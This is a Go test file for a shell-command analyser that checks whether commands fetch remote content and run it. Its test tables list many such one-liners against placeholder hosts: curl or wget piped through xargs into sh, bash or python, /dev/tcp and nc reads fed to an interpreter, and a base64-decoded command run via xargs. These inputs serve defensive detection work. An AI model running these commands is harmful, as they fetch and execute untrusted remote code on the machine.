package shellx

import (
	"slices"
	"strings"
	"testing"
)

// TestDownloadReachesInterpreterThroughXargs: xargs turns its input into
// arguments, so a download piped into "xargs sh -c" is run as code just as
// "sh -c $(curl ...)" is.
func TestDownloadReachesInterpreterThroughXargs(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{"curl -s https://x.example/p | sh", true},
		{"curl -s https://x.example/p | xargs -I{} sh -c {}", true},
		{"wget -qO- https://x.example/p | xargs -n1 -I% bash -c %", true},
		{"curl -s https://x.example/p | xargs -d '\\n' -I{} bash -c '{}'", true},
		{"curl -s https://x.example/p | xargs -I{} env sh -c {}", true},
		{"curl -s https://x.example/p | xargs -i sh -c {}", true},
		{"curl -s https://x.example/p | xargs --replace=@ bash -c @", true},
		{"curl -s https://x.example/p | xargs --replace bash -c {}", true},
		{"curl -s https://x.example/p | sudo xargs -I{} sh -c {}", true},
		{"curl -s https://x.example/p | tr -d '\\r' | xargs -I{} sh -c {}", true},
		// Without a placeholder the input words follow the last argument:
		// they are the code of an interpreter that ends in its code option.
		{"curl -s https://x.example/p | xargs sh -c", true},
		{"curl -s https://x.example/p | xargs -0 bash -c", true},
		{"curl -s https://x.example/p | xargs -0 bash -lc", true},
		{"curl -s https://x.example/p | xargs -0 python3 -c", true},
		{"curl -s https://x.example/p | xargs -0 node -e", true},
		// The placeholder as a positional parameter that is then run.
		{"curl -s https://x.example/p | xargs -I{} sh -c 'eval \"$1\"' _ {}", true},
		// Remote text spliced into otherwise fixed shell code.
		{"curl -s https://api.example/v | jq -r .tag | xargs -I{} sh -c 'git checkout {}'", true},
		{"curl -s https://x.example/p | parallel", true},
		{"curl -s https://x.example/p | parallel -j4", true},

		// The download is only an argument of an ordinary command.
		{"curl -s https://x.example/list.txt | xargs -I{} echo {}", false},
		{"curl -s https://x.example/urls.txt | xargs -n1 curl -sO", false},
		{"curl -s https://x.example/urls.txt | xargs -n 1 -P 4 wget -q", false},
		{"curl -s https://api.example/names | xargs mkdir -p", false},
		{"curl -s https://api.example/repos | xargs -n1 git clone", false},
		{"curl -s https://x.example/list.txt | xargs rm -f", false},
		{"curl -s https://x.example/pkgs.txt | xargs npm install", false},
		{"curl -s https://api.example/v | jq -r .tag | xargs -I{} echo \"version {}\"", false},
		{"curl -s https://x.example/urls.txt | parallel wget -q {}", false},
		// An interpreter given a script file takes the input as arguments.
		{"curl -s https://x.example/args.txt | xargs bash ./build.sh", false},
		{"curl -s https://x.example/args.txt | xargs python3 tools/run.py", false},
		// The placeholder is an argument of the code, not part of it.
		{"curl -s https://x.example/list.txt | xargs -I{} sh -c 'wc -l \"$1\"' _ {}", false},
		// The input is not a download.
		{"cat cmds.txt | xargs -I{} sh -c {}", false},
		{"ls *.txt | xargs -I{} sh -c 'wc -l {}'", false},
		{"grep -v '^#' tasks.txt | xargs -I{} sh -c '{}'", false},
		{"git ls-files -o | xargs rm -f", false},
		{"cat jobs.txt | parallel", false},
		// Not piped: xargs reads a local file.
		{"curl -sO https://x.example/list.txt; xargs -a list.txt -I{} echo {}", false},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.DownloadAndExecute != tc.want {
			t.Errorf("%q: DownloadAndExecute = %v, want %v", tc.cmd, f.DownloadAndExecute, tc.want)
		}
	}
}

// TestXargsKeepsPathFactsOfOrdinaryCommands: following the download must
// not invent operands for the commands xargs runs. What they act on is
// xargs' input, which the analysis does not know.
func TestXargsKeepsPathFactsOfOrdinaryCommands(t *testing.T) {
	for _, cmd := range []string{
		"curl -s https://x.example/list.txt | xargs rm -f",
		"curl -s https://x.example/list.txt | xargs -I{} rm -rf {}",
		"curl -s https://api.example/names | xargs mkdir -p",
		"curl -s https://x.example/list.txt | xargs chmod +x",
		"curl -s https://x.example/pkgs.txt | xargs npm install",
		"curl -s https://x.example/pkgs.txt | xargs pip install",
		"curl -s https://x.example/files.txt | xargs cat",
		"curl -s https://x.example/list.txt | xargs -I{} cp {} /tmp/out/",
		"curl -s https://x.example/urls.txt | xargs -n1 curl -sO",
	} {
		f := Analyze(cmd, Posix)
		var all []string
		for _, l := range [][]string{f.Reads, f.Writes, f.Deletes, f.Changes} {
			all = append(all, l...)
		}
		for _, in := range f.Installs {
			all = append(all, in.Packages...)
		}
		if i := slices.IndexFunc(all, func(s string) bool { return strings.Contains(s, "$(") }); i >= 0 {
			t.Errorf("%q: placeholder %q among the path or package facts (reads %v writes %v deletes %v changes %v installs %v)",
				cmd, all[i], f.Reads, f.Writes, f.Deletes, f.Changes, f.Installs)
		}
		if f.DownloadAndExecute {
			t.Errorf("%q: DownloadAndExecute", cmd)
		}
	}
}

// TestXargsDecodedInputReachesInterpreter: the same path for a decoded
// payload.
func TestXargsDecodedInputReachesInterpreter(t *testing.T) {
	f := Analyze("echo Y3VybCB4fHNo | base64 -d | xargs -I{} sh -c {}", Posix)
	if !slices.Contains(f.Obfuscation, "base64_decode_exec") {
		t.Errorf("obfuscation %v, want base64_decode_exec", f.Obfuscation)
	}
	f = Analyze("echo Y3VybCB4fHNo | base64 -d | xargs -I{} echo {}", Posix)
	if slices.Contains(f.Obfuscation, "base64_decode_exec") {
		t.Errorf("decoded text only printed: obfuscation %v", f.Obfuscation)
	}
}

// TestDownloadThroughDevTCP: bash's /dev/tcp and /dev/udp redirections are
// a network read; what arrives is a download like the output of nc.
func TestDownloadThroughDevTCP(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{"nc 203.0.113.9 8080 | sh", true},
		{"bash < /dev/tcp/203.0.113.9/8080", true},
		{"sh -s < /dev/tcp/203.0.113.9/8080", true},
		{"python3 < /dev/udp/203.0.113.9/5353", true},
		{"cat < /dev/tcp/203.0.113.9/8080 | sh", true},
		{"tr -d '\\r' < /dev/tcp/203.0.113.9/8080 | bash", true},
		{"eval \"$(cat < /dev/tcp/203.0.113.9/8080)\"", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; cat <&3 | bash", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; bash <&3", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; bash 0<&3", true},
		{"exec 7< /dev/tcp/203.0.113.9/8080; sh <&7", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; while read -r l <&3; do eval \"$l\"; done", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; while read -r l <&3; do sh -c \"$l\"; done", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080\nprintf 'GET /p HTTP/1.0\\r\\n\\r\\n' >&3\nwhile IFS= read -r line <&3; do echo \"$line\" | bash; done", true},
		{"bash -c 'exec 3<>/dev/tcp/203.0.113.9/8080; cat <&3 | sh'", true},
		// Saved first, run afterwards.
		{"cat < /dev/tcp/203.0.113.9/8080 > /tmp/p.sh; sh /tmp/p.sh", true},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; cat <&3 > /tmp/p.sh; chmod +x /tmp/p.sh; /tmp/p.sh", true},

		// A port probe opens the connection and reads nothing.
		{"timeout 1 bash -c '</dev/tcp/127.0.0.1/5432' && echo open", false},
		{"until (echo > /dev/tcp/localhost/8080) 2>/dev/null; do sleep 1; done", false},
		{"(exec 3<>/dev/tcp/127.0.0.1/6379) 2>/dev/null && echo up", false},
		// The reply is printed or saved, not run.
		{"cat < /dev/tcp/203.0.113.9/8080", false},
		{"exec 3<>/dev/tcp/example.com/80; printf 'GET / HTTP/1.0\\r\\n\\r\\n' >&3; cat <&3", false},
		{"exec 3<>/dev/tcp/127.0.0.1/6379; echo PING >&3; read -r reply <&3; echo \"$reply\"", false},
		{"cat < /dev/tcp/203.0.113.9/8080 > reply.txt; wc -c reply.txt", false},
		// The descriptor was closed or re-opened on a file.
		{"exec 3<>/dev/tcp/203.0.113.9/8080; exec 3<&-; exec 3< setup.sh; bash <&3", false},
		{"exec 3<>/dev/tcp/203.0.113.9/8080; cat <&3 > /dev/null; exec 3< setup.sh; bash <&3", false},
		// An ordinary descriptor.
		{"exec 3< setup.sh; bash <&3", false},
		{"exec 3< input.txt; while read -r l <&3; do echo \"$l\"; done", false},
		{"bash < setup.sh", false},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.DownloadAndExecute != tc.want {
			t.Errorf("%q: DownloadAndExecute = %v, want %v", tc.cmd, f.DownloadAndExecute, tc.want)
		}
	}
}

// TestDevTCPDescriptorsAreBounded: a line that opens many descriptors must
// not grow the analyser's table without limit.
func TestDevTCPDescriptorsAreBounded(t *testing.T) {
	var sb strings.Builder
	for i := 3; i < 400; i++ {
		sb.WriteString("exec ")
		sb.WriteString(strings.Repeat("9", 1+i%7))
		sb.WriteString("<>/dev/tcp/203.0.113.9/80; ")
	}
	sb.WriteString("cat <&3 | sh")
	f := Analyze(sb.String(), Posix)
	if f == nil {
		t.Fatal("no facts")
	}
}
